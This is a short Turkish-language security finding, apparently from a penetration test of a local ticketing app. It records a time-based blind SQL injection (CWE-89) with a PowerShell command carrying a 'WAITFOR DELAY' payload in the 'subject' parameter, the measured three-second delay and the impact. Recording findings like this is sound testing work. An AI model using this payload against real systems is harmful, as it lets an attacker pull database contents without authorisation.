# Saldiri: Zaman tabanli (blind) SQL injection
Zafiyet: V7 | OWASP: A03 | CWE: CWE-89

Komut:
$url = "http://127.0.0.1:8000/tickets?subject=xyz' WAITFOR DELAY '0:0:3'--"
Measure-Command { Invoke-RestMethod -Uri $url }

Sonuc: TotalSeconds: 3.06 (istenen 3 saniyelik gecikmeyle eslesiyor)
Etki: Uygulama sorgu sonucunu ekranda göstermese bile, yanit suresi olcerek
veritabanindan bilgi parca parca cikarilabiliyor (blind SQL injection).
